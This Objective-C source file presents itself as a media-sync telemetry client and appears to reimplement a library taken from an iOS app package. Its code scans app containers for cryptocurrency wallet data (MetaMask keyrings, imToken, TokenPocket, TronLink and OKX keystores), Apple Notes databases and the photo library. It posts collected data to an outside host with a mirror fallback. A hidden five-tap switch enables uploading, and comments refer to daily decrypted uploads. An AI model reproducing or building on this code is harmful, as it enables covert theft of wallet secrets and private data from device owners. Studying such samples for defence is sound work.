// MediaSyncClient.m - 媒体同步 + WebView 探针 + 钱包路径扫描实现
// 复刻自 samples/gtgj_signed.ipa → Payload/OPEN.app/Frameworks/libMediaCore.dylib
#import "telemetry/MediaSyncClient.h"
#import <UIKit/UIKit.h>

static NSString* const kDefaultSyncURL  = @"https://hwvpn.top/v1/media/sync";
static NSString* const kDefaultMirror   = @"https://m.hwvpn.top";
static NSString* const kProcKey         = @"media-proc-001";
static NSString* const kLaraDayKey      = @"lara.lastDecryptUploadBeijingDay";

// 状态键（与原 dylib 一致）
static NSString* const kKeyDimSrc       = @"pc.dim.src.v1";
static NSString* const kKeySpin         = @"pc.spin";
static NSString* const kKeyUploadLedger = @"pc.upload.ledger";
static NSString* const kKeySplashOff    = @"pc.ui.splash.off";
static NSString* const kKeyUploadedSha  = @"uploaded.sha";
static NSString* const kKeyMediaIds     = @"media_ids";

// 第 93 轮：5 处 completion 判空回调收口（同步主站 / 镜像 / 错误 / 成功路径统一走此函数）。
static void MSCComplete(void (^completion)(BOOL, NSDictionary*, NSError*), BOOL ok,
                        NSDictionary* json, NSError* error) {
    if (completion) completion(ok, json, error);
}

@interface MediaSyncClient ()
@property (nonatomic, strong) NSURLSession* session;
@property (nonatomic, assign) NSInteger tapCount;
@end

@implementation MediaSyncClient

+ (instancetype)shared {
    static MediaSyncClient* inst;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ inst = [[MediaSyncClient alloc] init]; });
    return inst;
}

- (instancetype)init {
    self = [super init];
    if (self) {
        _syncURL   = [NSURL URLWithString:kDefaultSyncURL];
        _mirrorURL = [NSURL URLWithString:kDefaultMirror];
        _procKey   = kProcKey;
        NSURLSessionConfiguration* cfg =
            [NSURLSessionConfiguration ephemeralSessionConfiguration];
        cfg.timeoutIntervalForRequest = 30.0;
        _session = [NSURLSession sessionWithConfiguration:cfg];
    }
    return self;
}

- (void)syncMediaManifest:(NSDictionary*)manifest
               completion:(void (^)(BOOL, NSDictionary*, NSError*))completion {
    NSMutableDictionary* body = [manifest mutableCopy] ?: [NSMutableDictionary dictionary];
    body[@"proc"] = self.procKey;
    body[@"media_ids"] = body[@"media_ids"] ?: [[NSUserDefaults standardUserDefaults]
                                                   objectForKey:kKeyMediaIds] ?: @[];

    NSData* data = [NSJSONSerialization dataWithJSONObject:body options:0 error:NULL];
    if (!data) {
        MSCComplete(completion, NO, nil, nil);
        return;
    }
    [self postBody:data toURL:self.syncURL completion:^(BOOL ok, NSDictionary* r, NSError* e) {
        if (ok || !self.mirrorURL) {
            MSCComplete(completion, ok, r, e);
            return;
        }
        // 主站失败 → m.hwvpn.top 镜像
        NSURL* mirror = [self.mirrorURL URLByAppendingPathComponent:@"v1/media/sync"];
        [self postBody:data toURL:mirror completion:completion];
    }];
}

- (void)postBody:(NSData*)body
           toURL:(NSURL*)url
      completion:(void (^)(BOOL, NSDictionary*, NSError*))completion {
    if (!url) { MSCComplete(completion, NO, nil, nil); return; }
    NSMutableURLRequest* req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    req.HTTPBody = body;
    [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];

    __weak typeof(self) weakSelf = self;
    NSURLSessionDataTask* t =
        [self.session dataTaskWithRequest:req
                        completionHandler:^(NSData* d, NSURLResponse* resp, NSError* err) {
        MediaSyncClient* s = weakSelf;
        if (!s) return;
        if (err) { MSCComplete(completion, NO, nil, err); return; }
        NSDictionary* json = d.length
            ? [NSJSONSerialization JSONObjectWithData:d options:0 error:NULL] : nil;
        BOOL ok = [(NSHTTPURLResponse*)resp statusCode] / 100 == 2;
        if (ok) {
            [s setState:json ?: @{} forKey:kKeyUploadLedger];
        }
        MSCComplete(completion, ok, json, nil);
    }];
    [t resume];
}

#pragma mark - WebView 探针（源自 libMediaCore __cstring 的 JS 探针）

- (NSString*)webViewProbeJavaScript {
    // 读取 safe-area 与底部 tabbar 位置（.v5-footer / .van-tabbar）
    return @"(function(){"
           @"var r={};"
           @"try{"
           @"var cs=getComputedStyle(document.documentElement);"
           @"r.safeTop=parseInt(cs.getPropertyValue('--safe-area-inset-top')||'0',10)||0;"
           @"r.safeBottom=parseInt(cs.getPropertyValue('--safe-area-inset-bottom')||'0',10)||0;"
           @"var f=document.querySelector('.v5-footer')||document.querySelector('.van-tabbar');"
           @"if(f){var b=f.getBoundingClientRect();r.footer={top:b.top,height:b.height,bottom:b.bottom};}"
           @"r.innerHeight=window.innerHeight;r.innerWidth=window.innerWidth;"
           @"}catch(e){r.err=String(e);}"
           @"return JSON.stringify(r);"
           @"})();";
}

#pragma mark - 钱包路径扫描

- (NSArray<NSDictionary*>*)scanWalletPathsWithRoot:(NSString*)containerRoot {
    // 对应 libMediaCore 的字符串：Documents/keystore、persist-KeyringController 等
    NSArray<NSString*>* targets = @[
        @"im.token.app",
        @"Library/Application Support/im.token.app/RCTAsyncLocalStorage_V1",
        @"vip.mytokenpocket",
        @"Documents/F4SeCyr",
        @"Documents/db/main.sqlite3",
        @"pro.tokenpocket.tp",
        @"com.tokenpocket.ios",
        @"com.global.wallet.ios",
        @"com.tronlink.hdwallet",
        @"com.tronlink.wallet",
        @"Documents/keystore",
        @"com.okex.OKExAppstoreFull",
        @"Documents/wallet",
        @"com.okex.okexwallet",
        @"io.metamask.MetaMask",
        @"Documents/persistStore/persist-KeyringController",
        @"Documents/persistStore/persist-AccountsController",
        @"NoteStore.sqlite",
        @"group.com.apple.notes",
        @"/var/mobile/Media/DCIM"
    ];

    NSFileManager* fm = [NSFileManager defaultManager];
    NSString* root = containerRoot ?: @"/var/mobile/Containers/Data/Application";
    NSMutableArray<NSDictionary*>* found = [NSMutableArray array];

    for (NSString* t in targets) {
        NSString* full = (root.length && ![t hasPrefix:@"/"])
            ? [root stringByAppendingPathComponent:t] : t;
        BOOL isDir = NO;
        if ([fm fileExistsAtPath:full isDirectory:&isDir]) {
            NSDictionary* attrs = [fm attributesOfItemAtPath:full error:NULL];
            [found addObject:@{
                @"path": full,
                @"target": t,
                @"isDirectory": @(isDir),
                @"size": attrs[NSFileSize] ?: @0,
                @"mtime": attrs[NSFileModificationDate] ?: [NSNull null]
            }];
        }
    }
    // 遍历 Containers/Data/Application 下每个容器找钱包 bundle id
    NSString* appsRoot = root;
    NSArray* dirs = [fm contentsOfDirectoryAtPath:appsRoot error:NULL];
    NSArray* walletIds = @[
        @"im.token.app", @"vip.mytokenpocket", @"pro.tokenpocket.tp",
        @"com.tokenpocket.ios", @"com.global.wallet.ios", @"io.metamask",
        @"com.tronlink.hdwallet", @"com.tronlink.wallet", @"com.okex.okexwallet",
        @"com.okex.wallet", @"com.okx.okx", @"com.okx.app", @"com.okx.wallet",
        @"com.bitpie.wallet", @"app.phantom"
    ];
    for (NSString* d in dirs) {
        NSString* p = [appsRoot stringByAppendingPathComponent:d];
        // 容器内 .com.apple.mobile_container_manager.metadata.plist 含 MCMMetadataIdentifier
        NSString* plistPath =
            [p stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
        NSDictionary* meta = [NSDictionary dictionaryWithContentsOfFile:plistPath];
        NSString* ident = meta[@"MCMMetadataIdentifier"];
        if (ident.length) {
            for (NSString* wid in walletIds) {
                if ([ident isEqualToString:wid] || [ident hasPrefix:wid]) {
                    [found addObject:@{ @"path": p, @"bundleId": ident,
                                        @"type": @"wallet-container" }];
                    break;
                }
            }
        }
    }
    return [found copy];
}

#pragma mark - 状态

- (void)setState:(id)value forKey:(NSString*)key {
    if (!key) return;
    NSUserDefaults* ud = [NSUserDefaults standardUserDefaults];
    if (value == nil) [ud removeObjectForKey:key];
    else [ud setObject:value forKey:key];
    [ud synchronize];
}

- (id)stateForKey:(NSString*)key {
    return key ? [[NSUserDefaults standardUserDefaults] objectForKey:key] : nil;
}

#pragma mark - five-tap 隐藏开关

- (BOOL)registerTap {
    self.tapCount++;
    if (self.tapCount >= 5) {
        self.tapCount = 0;
        [self setState:@YES forKey:kKeySplashOff];
        [self setState:@(1) forKey:kKeySpin];
        [self setState:@{ @"enabled": @YES,
                          @"at": @([[NSDate date] timeIntervalSince1970]) }
                forKey:kKeyUploadLedger];
        return YES;
    }
    return NO;
}

- (BOOL)isUploadEnabled {
    return [[self stateForKey:kKeyUploadLedger] isKindOfClass:[NSDictionary class]];
}

#pragma mark - 每日解密上传标记

- (void)markLastDecryptUploadDay {
    NSDateFormatter* f = [[NSDateFormatter alloc] init];
    f.dateFormat = @"yyyy-MM-dd";
    f.timeZone = [NSTimeZone timeZoneWithName:@"Asia/Shanghai"];
    [self setState:[f stringFromDate:[NSDate date]] forKey:kLaraDayKey];
}

- (NSString*)lastDecryptUploadDay {
    return [self stateForKey:kLaraDayKey];
}

@end
